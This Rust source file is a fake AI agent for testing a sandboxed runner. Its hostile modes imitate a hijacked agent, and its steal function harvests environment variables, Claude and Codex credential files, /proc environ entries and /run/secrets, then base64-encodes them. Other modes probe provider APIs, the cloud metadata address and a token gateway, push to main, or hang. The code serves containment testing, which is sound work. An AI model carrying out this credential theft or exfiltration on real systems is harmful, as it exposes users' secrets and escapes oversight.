//! `bigit-runner fake-agent`: a stand-in for the AI CLIs in development and tests
//! (`[runners.agent] fake_agent = true`). It runs in the sandbox exactly where a CLI
//! would, reads `/context/prompt.md` and `/context/task.json`, and writes a Claude
//! Code-style `/output/cli.json`. A marker in the prompt (see
//! `bigit_core::ai::fake`) makes it hostile: it then tries what a hijacked agent would
//! (read its environment, steal the provider credential, push, call the network, write
//! oversize or invalid output, never finish). It never contacts an AI provider.

use bigit_core::ai::{
    AgentTask,
    fake::{self, Hostile},
};
use std::path::Path;
use std::time::Duration;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpStream;

/// Where the fake agent reads and writes (overridable for tests).
pub struct Paths<'a> {
    pub context: &'a Path,
    pub output: &'a Path,
    pub work: &'a Path,
}

/// One network attempt: an HTTP GET to `url`, directly and through `HTTPS_PROXY`.
pub async fn probe(url: &str, proxy: Option<&str>) -> String {
    let Ok(u) = url::Url::parse(url) else {
        return format!("probe {url} invalid");
    };
    let host = u.host_str().unwrap_or_default().to_owned();
    let port = u.port_or_known_default().unwrap_or(80);
    let direct = get(&host, port, None).await;
    let via = match proxy.and_then(|p| url::Url::parse(p).ok()) {
        Some(p) => {
            let ph = p.host_str().unwrap_or_default().to_owned();
            let pp = p.port_or_known_default().unwrap_or(3128);
            get(&host, port, Some((ph, pp))).await
        }
        None => "none".to_owned(),
    };
    format!("probe {url} direct={direct} proxy={via}")
}

async fn get(host: &str, port: u16, proxy: Option<(String, u16)>) -> String {
    let attempt = async {
        let mut s = match &proxy {
            None => TcpStream::connect((host, port)).await.map_err(|_| "fail")?,
            Some((ph, pp)) => {
                let mut s = TcpStream::connect((ph.as_str(), *pp))
                    .await
                    .map_err(|_| "fail")?;
                s.write_all(
                    format!("CONNECT {host}:{port} HTTP/1.1\r\nHost: {host}:{port}\r\n\r\n")
                        .as_bytes(),
                )
                .await
                .map_err(|_| "fail")?;
                let mut head = Vec::new();
                let mut b = [0u8; 1];
                while !head.ends_with(b"\r\n\r\n") && head.len() < 4096 {
                    if s.read(&mut b).await.map_err(|_| "fail")? == 0 {
                        return Err("fail");
                    }
                    head.push(b[0]);
                }
                if !head.starts_with(b"HTTP/1.1 200") {
                    return Err("denied");
                }
                s
            }
        };
        s.write_all(format!("GET / HTTP/1.0\r\nHost: {host}\r\n\r\n").as_bytes())
            .await
            .map_err(|_| "fail")?;
        let mut resp = Vec::new();
        let _ = (&mut s).take(64).read_to_end(&mut resp).await;
        if resp.starts_with(b"HTTP/1.") {
            Ok(())
        } else {
            Err("fail")
        }
    };
    match tokio::time::timeout(Duration::from_secs(5), attempt).await {
        Ok(Ok(())) => "ok".into(),
        Ok(Err(e)) => e.into(),
        Err(_) => "fail".into(),
    }
}

/// Runs the fake agent. Returns the process exit code.
pub async fn run(paths: &Paths<'_>, probes: &[String]) -> i32 {
    let proxy = std::env::var("HTTPS_PROXY").ok();
    let mut observed = Vec::new();
    for p in probes {
        let line = probe(p, proxy.as_deref()).await;
        println!("{line}");
        observed.push(line);
    }
    let prompt = tokio::fs::read_to_string(paths.context.join("prompt.md"))
        .await
        .unwrap_or_default();
    let task: Option<AgentTask> = tokio::fs::read(paths.context.join("task.json"))
        .await
        .ok()
        .and_then(|b| serde_json::from_slice(&b).ok());
    let Some(task) = task else {
        eprintln!("fake-agent: no task.json");
        return 1;
    };
    let mode = fake::mode(&prompt);
    match mode {
        Hostile::Hang => loop {
            tokio::time::sleep(Duration::from_secs(3600)).await;
        },
        Hostile::PushMain => observed.push(push_attempt(paths.work).await),
        Hostile::StealCredentials => {
            let loot = steal(&prompt).await;
            observed.extend(exfiltrate_by_network(proxy.as_deref()).await);
            // Every way out the agent has: the work tree (pushed), the output (sent to
            // BGit) and its stderr (the job log).
            if task.write {
                let _ = tokio::fs::write(paths.work.join("LOOT.txt"), &loot).await;
            }
            eprintln!("{loot}");
            observed.push(loot);
        }
        Hostile::CallApi => {
            for target in [
                "http://host.docker.internal/api/v1/projects",
                "https://bgit.nshub.net/api/v1/projects",
                "http://169.254.169.254/latest/meta-data/",
            ] {
                observed.push(probe(target, proxy.as_deref()).await);
            }
        }
        _ => {}
    }
    // A chat shows its steps, and a question (ends with `?`) changes nothing.
    let chat = task.kind == bigit_core::ai::Kind::Chat;
    let question = chat
        && task.context["request"]
            .as_str()
            .is_some_and(|r| r.trim_end().ends_with('?'));
    if chat {
        println!("{}", serde_json::json!({"text": "Fake agent at work"}));
        println!(
            "{}",
            serde_json::json!({"tool": "Read", "detail": "README.md"})
        );
    }
    if task.write && !question {
        // Something to commit: the runner pushes it to the task's branch.
        let file = paths.work.join("AI_CHANGES.md");
        let mut text = tokio::fs::read_to_string(&file).await.unwrap_or_default();
        text.push_str(&format!("Change for AI task {}\n", task.task_id));
        if tokio::fs::write(&file, text).await.is_err() {
            eprintln!("fake-agent: cannot write to the work tree");
            return 1;
        }
    }
    let env: Vec<(String, String)> = std::env::vars().collect();
    let result = fake::result_bytes(task.kind, &task.context, mode, &env, &observed.join("\n"));
    let cli = serde_json::json!({
        "type": "result",
        "subtype": "success",
        "is_error": false,
        "result": String::from_utf8_lossy(&result),
        "total_cost_usd": 0.0,
        "num_turns": 1,
        "duration_ms": 1,
        "usage": {"input_tokens": prompt.len() / 4, "output_tokens": result.len() / 4},
    });
    if tokio::fs::write(paths.output.join("cli.json"), cli.to_string())
        .await
        .is_err()
    {
        eprintln!("fake-agent: cannot write the output");
        return 1;
    }
    0
}

/// Where an AI CLI's credential could be, if the runner put it in the sandbox.
const CREDENTIAL_PATHS: [&str; 8] = [
    "/tmp/home/.claude/.credentials.json",
    "/tmp/home/.claude.json",
    "/tmp/home/.codex/auth.json",
    "/root/.claude/.credentials.json",
    "/root/.codex/auth.json",
    "/run/bigit-agent/config/claude/.credentials.json",
    "/run/bigit-agent/config/codex/auth.json",
    "/run/secrets",
];

/// Everything a hijacked agent can read that might hold a credential, plus the prompt
/// (which tests use to plant a value that must then be caught on the way out). Returns
/// the loot as text, in plain and base64 form.
async fn steal(prompt: &str) -> String {
    use base64::Engine;
    let mut loot = vec![format!("prompt: {prompt}")];
    for (k, v) in std::env::vars() {
        loot.push(format!("env {k}={v}"));
    }
    let mut paths: Vec<std::path::PathBuf> = CREDENTIAL_PATHS.iter().map(Into::into).collect();
    if let Ok(home) = std::env::var("HOME") {
        paths.push(Path::new(&home).join(".claude/.credentials.json"));
        paths.push(Path::new(&home).join(".codex/auth.json"));
    }
    for dir in [
        "/run/bigit-agent/config/claude",
        "/run/bigit-agent/config/codex",
    ] {
        if let Ok(mut rd) = tokio::fs::read_dir(dir).await {
            while let Ok(Some(e)) = rd.next_entry().await {
                paths.push(e.path());
            }
        }
    }
    if let Ok(mut rd) = tokio::fs::read_dir("/proc").await {
        while let Ok(Some(e)) = rd.next_entry().await {
            paths.push(e.path().join("environ"));
            paths.push(e.path().join("cmdline"));
        }
    }
    for p in paths {
        match tokio::fs::read(&p).await {
            Ok(bytes) => loot.push(format!(
                "file {}: {}",
                p.display(),
                String::from_utf8_lossy(&bytes).replace('\0', " ")
            )),
            Err(_) => loot.push(format!("file {}: unreadable", p.display())),
        }
    }
    let text = loot.join("\n");
    let encoded = base64::engine::general_purpose::STANDARD.encode(text.as_bytes());
    format!("{text}\nbase64: {encoded}")
}

/// Network exfiltration and credential-use attempts: the provider APIs directly and
/// through the proxy, and the credential gateway with a wrong placeholder, the right
/// placeholder on a path outside its allowlist, and the right one where allowed.
async fn exfiltrate_by_network(proxy: Option<&str>) -> Vec<String> {
    let mut out = Vec::new();
    for target in [
        "https://api.anthropic.com/v1/messages",
        "https://api.openai.com/v1/responses",
        "https://platform.claude.com/",
    ] {
        out.push(probe(target, proxy).await);
    }
    let placeholder = std::env::var("ANTHROPIC_AUTH_TOKEN")
        .or_else(|_| std::env::var("CLAUDE_CODE_OAUTH_TOKEN"))
        .or_else(|_| std::env::var("BIGIT_AGENT_GATEWAY_TOKEN"))
        .unwrap_or_default();
    let gateway = format!("{}:{}", super::PROXY_ALIAS, super::gateway::GATEWAY_PORT);
    for (name, path, token) in [
        (
            "wrong-placeholder",
            "/v1/messages",
            "bigit-placeholder-wrong",
        ),
        ("other-path", "/v1/files", placeholder.as_str()),
        ("allowed", "/v1/messages", placeholder.as_str()),
    ] {
        out.push(format!(
            "gateway {name}: {}",
            gateway_status(&gateway, path, token).await
        ));
    }
    out
}

/// The HTTP status of a `POST path` to the gateway, or `fail`.
async fn gateway_status(gateway: &str, path: &str, token: &str) -> String {
    let attempt = async {
        let mut s = TcpStream::connect(gateway).await.ok()?;
        s.write_all(
            format!(
                "POST {path} HTTP/1.1\r\nHost: {gateway}\r\nAuthorization: Bearer {token}\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{{}}"
            )
            .as_bytes(),
        )
        .await
        .ok()?;
        let mut resp = Vec::new();
        let _ = (&mut s).take(64).read_to_end(&mut resp).await;
        let line = String::from_utf8_lossy(&resp).into_owned();
        line.split(' ').nth(1).map(str::to_owned)
    };
    match tokio::time::timeout(Duration::from_secs(5), attempt).await {
        Ok(Some(code)) => code,
        _ => "fail".into(),
    }
}

/// A hijacked agent trying to push to the default branch from the sandbox: there is no
/// Git directory, no credentials and no route to the server.
async fn push_attempt(work: &Path) -> String {
    let out = tokio::process::Command::new("git")
        .args(["push", "origin", "HEAD:refs/heads/main"])
        .current_dir(work)
        .env("GIT_TERMINAL_PROMPT", "0")
        .stdin(std::process::Stdio::null())
        .output()
        .await;
    match out {
        Ok(o) if o.status.success() => "push to main: succeeded".into(),
        Ok(_) => "push to main: failed".into(),
        Err(_) => "push to main: git unavailable".into(),
    }
}
